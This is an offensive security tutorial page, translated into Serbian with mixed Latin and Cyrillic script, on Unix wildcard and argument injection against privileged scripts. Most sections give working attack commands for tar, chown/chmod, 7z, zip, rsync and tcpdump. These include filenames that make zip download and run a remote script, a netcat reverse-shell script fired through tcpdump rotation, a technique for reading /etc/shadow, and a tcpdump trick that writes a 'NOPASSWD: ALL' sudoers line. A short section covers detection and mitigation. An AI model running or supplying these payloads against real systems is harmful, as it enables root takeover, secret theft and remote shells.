# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Trikovi sa džokerima štede trud

{{#include ../../banners/hacktricks-training.md}}

> Убацивање аргумената преко џокера (познатог и као *glob*) **настаје када** привилегована скрипта покрене Unix бинарни програм као што су `tar`, `chown`, `rsync`, `zip`, `7z`, … са нецитираним џокером као што је `*`.  
> Пошто љуска проширује џокер **пре** него што покрене бинарни програм, нападач који може да креира датотеке у радном директоријуму може да направи називе датотека који почињу са `-`, тако да се тумаче као **опције уместо података**, чиме се ефективно подмећу произвољне заставице или чак команде.<sup>[[6]](#references)</sup>
> Ова страница прикупља корисне технике и најновија истраживања до 2026. године.

За откривање привилегованих послова погледајте [cron и systemd тајмере](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). За изложеност rsync-а специфичну за демоне погледајте [тестирање rsync-а на продор](../../network-services-pentesting/873-pentesting-rsync.md).

## chown / chmod

Možete **kopirati vlasnika/grupu ili bitove dozvola iz referentne datoteke** zloupotrebom zastavice `--reference` kada džoker znak proširi naziv datoteke koji izgleda kao opcija.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Kada root kasnije izvrši nešto poput:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

Prošireni `--reference=.drf.php` ima prednost nad izričito navedenim vlasnikom/režimom, pa odgovarajuće datoteke nasleđuju metapodatke iz `.drf.php` (i, uz gorenavedeno podešavanje, postaju upisive za napadača).<sup>[[6]](#references)</sup>

Pregledajte celu privilegovanu pomoćnu skriptu, a ne samo njen red `chown`. Promena vlasništva može da ukloni set-user-ID ili set-group-ID bitove; [POSIX ponašanje u privilegovanom slučaju prepušta implementaciji](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). Kasniji `chmod` u istom poslu može ponovo da postavi te bitove na datotekama koje je prethodno odabrao, čime se menja ishod. Pre nego što ovo smatrate putem do izvršnih privilegija, proverite stvarni redosled komandi, direktorijum sa upisivim globom, ponašanje pri radu sa pogođenom datotekom i vezama, rezultat promene vlasnika i režima, kao i to da li montirani sistem datoteka poštuje set-user-ID. Ako pomoćna skripta ne može da se pročita, ti koraci ostaju nepoznati.

*PoC i alat*: [`wildpwn`](https://github.com/localh0t/wildpwn) (kombinovani napad).<sup>[[7]](#references)</sup>
Pogledajte i klasični rad kompanije DefenseCode za detalje.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` u privilegovanoj skripti

Pregledajte skriptu koja se pokreće kao root i kopira iz radnog direktorijuma koji je odabrao pozivalac, koristeći goli glob, na primer `cp .version * /etc/app/staged/`, kada korisnik sa nižim privilegijama tamo može da kreira nazive datoteka. GNU `cp` može da protumači naziv datoteke koji počinje crticom, a koji je proširen iz `*`, kao opciju. Njegova opcija `--preserve=mode` može da sačuva bitove režima izvorne datoteke u novoj kopiji, a `--target-directory` može da promeni odredište kopiranja. Pre nego što se potvrdi bilo koji od ovih efekata, potrebno je proveriti tačnu granu skripte, stanje odredišta, efektivne privilegije, pravila sistema datoteka i ponašanje GNU `cp`; samo tekst sudo pravila ili skripte ne dokazuje eskalaciju. Dodavanje prefiksa `./` operandima ili završavanje parsiranja opcija pomoću `--` sprečava ovakvo tumačenje naziva koji počinje crticom u GNU `cp` ([GNU Coreutils FAQ](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [priručnik za `cp`](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Izvršite proizvoljne komande zloupotrebom GNU tar funkcije **kontrolnih tačaka** i radnji koje se na njima izvršavaju.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Kada root pokrene, na primer, `tar -czf /root/backup.tgz *`, `shell.sh` se izvršava kao root.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>bsdtar / macOS компресор — напомена о заобилажењу

Подразумевани `tar` у новијим верзијама macOS-а (заснован на `libarchive`) *не* пружа интерфејс `--checkpoint` програма GNU tar, али bsdtar документује **--use-compress-program** за избор спољног компресора.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Када привилегована скрипта покрене `tar -cf backup.tar *`, тиме се бира `sh` преко жртвиног `PATH`-а, а bsdtar га покреће као компресор.<sup>[[11]](#references)</sup> То доказује убацивање опција, али само по себи не представља поуздан начин за произвољно извршавање команди: име датотеке настало проширењем џокер-знака не може да садржи `/`, а bsdtar прослеђује податке архиве, а не команду љуске коју је изабрао нападач. За извршавање кода потребна је и извршна датотека чије се име може контролисати, разрешена преко `PATH`-а, или други канал аргумената који омогућава навођење корисног програма.

---

## rsync

`rsync` омогућава замену удаљене љуске или удаљене извршне датотеке помоћу параметара командне линије као што су `-e` и `--rsync-path`.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Ако root касније архивира директоријум командом `rsync -az * backup:/srv/`, уметнута заставица може да покрене љуску путем механизма за удаљену љуску.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (режим `rsync`).

---

## 7-Zip / 7z / 7za

Чак и када привилегована скрипта *из предострожности* стави `--` испред џокер-знака (да заустави обраду опција), интерфејс командне линије 7-Zip-а прихвата **датотеке са списком датотека** ако се испред имена датотеке стави `@`. Комбинацијом тога и симболичке везе можете *извући произвољне датотеке*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Ако root изврши нешто попут:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip ће покушати да прочита `root.txt` (→ `/etc/shadow`) као списак датотека, одустати и **исписати садржај на stderr**.<sup>[[13]](#references)</sup>

Ово функционише и уз `-- *`, јер интерфејс командне линије 7-Zip-а изричито прихвата и обична имена датотека и `@listfiles` као позиционе уносе, па се дословно име датотеке попут `@root.txt` и даље обрађује на посебан начин.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Ubacivanje naredbi preko naziva arhive u Info-ZIP-u `zip -T`

Postoji zasebno mesto za izvršavanje koda kada privilegovani omotač **proverava arhivu čiji naziv je odabrao napadač** pomoću `zip -T`, čak i ako omotač prosleđuje taj naziv kao jedan argument pod navodnicima i nikada ne proširuje `*`. Pogođene Unix verzije Info-ZIP-a umeću putanju arhive u naredbu koja se koristi za pokretanje programa za proveru. Metaznakovi ljuske u **nazivu datoteke** arhive, a ne u unosu arhive niti u ubačenoj opciji `-TT`, mogu zatim da izvrše naredbe sa identitetom omotača.<sup>[[19]](#references)[[20]](#references)</sup>

Proverite status zakrpa instaliranog paketa: Debian je ovo ispravio u verziji `zip` 3.0-16, a zakrpe koje su proizvođači naknadno preneli mogu koristiti drugu verziju. macOS verzija programa `zip` nije bila pogođena u prvobitnom izveštaju.<sup>[[19]](#references)[[21]](#references)</sup>

U privremenom testnom direktorijumu na pogođenoj verziji, ova bezopasna proba pravi arhivu čiji doslovni naziv datoteke sadrži sintaksu ljuske, a zatim traži od `zip -T` da je proveri. Datoteka sa oznakom pokazuje da je naredbu za proveru obradila ljuska; za to **nije** potrebna kontrola nad sadržajem arhive, osim pravljenja ispravne arhive.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Nazivi članova koji liče na opcije

Postoje još dva praktična primitiva kada aplikacija prosleđuje nazive datoteka pod kontrolom korisnika programu `zip` (bilo preko džoker-znaka ili nabrajanjem naziva bez `--`). Za njih je potrebna kontrola nad argumentima koji se prosleđuju kao *članovi* , a ne nad putanjom arhive.<sup>[[2]](#references)[[3]](#references)</sup>

- RCE преко пробне куке: `-T` омогућава „тестирање архиве“, а `-TT <cmd>` замењује програм за тестирање произвољним програмом (дуги облик: `--unzip-command <cmd>`). Ако можете да убаците имена датотека која почињу са `-`, раздвојте заставице у различита имена датотека да би обрада кратких опција функционисала.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Napomene
- НЕ покушавајте са једним именом датотеке као што је `'-T -TT <cmd>'` — кратке опције се обрађују знак по знак и то неће успети. Користите засебне уносе као што је приказано.<sup>[[3]](#references)</sup>
- Ако апликација уклања косе црте из имена датотека, преузмите датотеку са самог хоста/IP адресе (подразумевана путања `/index.html`), сачувајте је локално помоћу `-O`, а затим је извршите.<sup>[[3]](#references)</sup>
- Обраду можете да отклоните помоћу `-sc` (приказује обрађени argv) или `-h2` (додатна помоћ) да бисте видели како се обрађују ваши уноси.<sup>[[3]](#references)</sup>

Пример (локално понашање у zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Извлачење/цурење података: Ако веб-слој приказује stdout/stderr програма `zip` (што је уобичајено код једноставних омотача), уметнуте заставице као што је `--help` или грешке услед неважећих опција појавиће се у HTTP одговору, потврђујући убацивање у командну линију и олакшавајући подешавање корисног оптерећења.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Dodatni kandidati za ubacivanje opcija

Kada privilegovani omotač proširuje upisiv direktorijum pomoću džokera, vredi proveriti ove dokumentovane opcije koje služe kao ulazne tačke.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Binarna datoteka | Zastavica za zloupotrebu | Efekat |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Prosledite komandni niz ljusci |
| `git`   | `-c core.sshCommand=<cmd>` | Koristite `<cmd>` umesto SSH-a za Git fetch/push |
| `scp`   | `-S <program>` | Koristite alternativni program za povezivanje kompatibilan sa SSH-om |

Ovi mehanizmi su korisni za proveru i pored klasičnih slučajeva sa *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Pronalaženje ranjivih omotača i poslova

Nedavne analize slučajeva i smernice za otkrivanje pokazuju da ubacivanje džokera/argv-a više nije samo problem **cron-a i tar-a** .<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> Ista klasa grešaka stalno se pojavljuje u:

- veb-funkcijama koje „preuzimaju sve kao zip/tar“ iz direktorijuma za otpremanje pod kontrolom napadača
- ljuskama za otklanjanje grešaka kod dobavljača/uređaja koje izlažu omotač za **tcpdump** sa poljima za naziv datoteke/filter pod kontrolom napadača
- poslovima pravljenja rezervnih kopija ili rotacije koji pozivaju `tar`, `rsync`, `7z`, `zip`, `chown` ili `chmod` nad upisivim direktorijumima

Korisne komande za trijažu (poziv `pspy` koristi dokumentovane zastavice za događaje procesa/datoteka i interval).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Brza heuristička pravila:

- `-- *` je dobro rešenje za mnoge GNU alate, ali **ne** i za `7z`/`7za`, jer se `@listfiles` obrađuju zasebno.<sup>[[13]](#references)</sup>
- Kod `zip` tražite omotače koji direktno nabrajaju nazive datoteka pod kontrolom korisnika; razdvajanje kratkih opcija (`-T` + `-TT <cmd>`) i dalje funkcioniše čak i bez glob-a ljuske.<sup>[[2]](#references)[[3]](#references)</sup>
- Kod `tcpdump` obratite posebnu pažnju na omotače koji vam omogućavaju da kontrolišete **nazive izlaznih datoteka**, **podešavanja rotacije** ili argumente za **ponovno reprodukovanje datoteke snimka** .<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>tcpdump opcije za rotaciju (-G/-W/-z): RCE putem ubacivanja argv-a u omotače

Kada ograničena ljuska ili omotač dobavljača sastavlja komandnu liniju za `tcpdump` konkatenacijom polja pod kontrolom korisnika (npr. parametra „naziv datoteke“) bez strogog citiranja/provere, možete podmetnuti dodatne zastavice za `tcpdump`. Kombinacija opcija `-G` (vremenski zasnovana rotacija), `-W` (ograničava broj datoteka) i `-z <cmd>` (komanda nakon rotacije) omogućava izvršavanje proizvoljnih komandi kao korisnik koji pokreće tcpdump (često root na uređajima).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Možete uticati na `argv` koji se prosleđuje programu `tcpdump` (npr. preko omotača kao što je `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- Omotač ne uklanja razmake ni tokene u polju za naziv datoteke koji počinju znakom `-`.<sup>[[4]](#references)</sup>

Класичан PoC (извршава скрипту за обрнуту љуску са путање у коју може да се уписује).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` ротира сваке секунде, а `-W 1` зауставља рад након једне ротиране датотеке; снимање мора да прими одговарајући пакет пре ротације.<sup>[[18]](#references)</sup>
- `-z <cmd>` покреће наредбу након ротације једном при свакој ротацији и прослеђује путању затворене датотеке за чување као аргумент; уверите се да обрада аргумената скрипте/интерпретатора одговара вашем корисном садржају.<sup>[[18]](#references)</sup>

Варијанте без преносивих медија:

- Ако имате неки други примитив за уписивање датотека (нпр. засебан омотач наредбе који омогућава преусмеравање излаза), поставите скрипту на познату путању и покрените `-z /path/script.sh`; ако је потребно, нека скрипта сама позове `/bin/sh`.<sup>[[18]](#references)</sup>
- Ако вам омотач произвођача дозвољава да изаберете путању ротиране датотеке, проверите контролу те путање само у комбинацији са наредбом након ротације која тумачи аргумент датотеке за чување; сама контрола путање не извршава садржај датотеке.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: tcpdump са џокерима/додатним аргументима → произвољно уписивање/читање и root привилегије

Пример лоше праксе у sudoers-у:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

Ово правило оставља доступно неколико опција према документованом парсеру програма tcpdump:<sup>[[3]](#references)[[18]](#references)</sup>
- Џокер `*` и попустљиви обрасци ограничавају само први аргумент `-w`. `tcpdump` прихвата више опција `-w`; последња има предност.<sup>[[3]](#references)[[18]](#references)</sup>
- Правило не фиксира остале опције, па су дозвољене `-Z`, `-r`, `-V` итд.<sup>[[3]](#references)[[18]](#references)</sup>

Релевантни примитиви су документовани у наставку.<sup>[[3]](#references)[[18]](#references)</sup>
- Замените одредишну путању другом опцијом `-w` (прва само задовољава sudoers).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Обилазак путање унутар прве опције `-w` ради изласка из ограниченог стабла директоријума.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Наметните власништво над излазом помоћу `-Z root` (креира датотеке у власништву root-а било где).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- PCAP-strukturisano upisivanje ponovnim reprodukovanjem posebno napravljenog zapisa preko `-r`. Izlaz `-w` sadrži binarna PCAP zaglavlja, pa to **nije** opšti zapis proizvoljnih bajtova uz potpuno očuvanje tačnosti. Tekstualni potrošač kao što je sudoers i dalje može prihvatiti kasniju liniju sadržaja uprkos tome što odbacuje zaglavlje kao neispravnu sintaksu; proverite ponašanje tog potrošača pre nego što se oslonite na upis.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Ponovo reprodukujte PCAP sa ugrađenom sudoers linijom</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Произвољно читање датотека/цурење тајни помоћу `-V <file>` (тумачи списак датотека за чување). Дијагностичке поруке о грешкама често исписују редове, чиме откривају садржај.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump: убацивање аргумента zip-а до RCE-а + погрешна sudo конфигурација tcpdump-а за ескалацију привилегија](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - комплетан ланац експлоатације](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - откривен потенцијални приступ љусци путем убацивања џокера](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Повратак у будућност: Unix џокери подивљали (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [позив `chown` у GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [позив `chmod` у GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [контролне тачке GNU tar-а](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [приручник за bsdtar(1)](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [приручник за rsync(1)](https://download.samba.org/pub/rsync/rsync.1)
- [13] [синтакса командне линије 7-Zip-а](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [приручник за flock(1)](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [приручник за OpenBSD `scp`](https://man.openbsd.org/scp)
- [18] [приручник за tcpdump(8)](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - ubrizgavanje komandi kroz opciju testiranja programa Info-ZIP](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - objava o ubrizgavanju komandi kroz opciju testiranja programa Info-ZIP](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian – ispravka ubacivanja komandi u Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
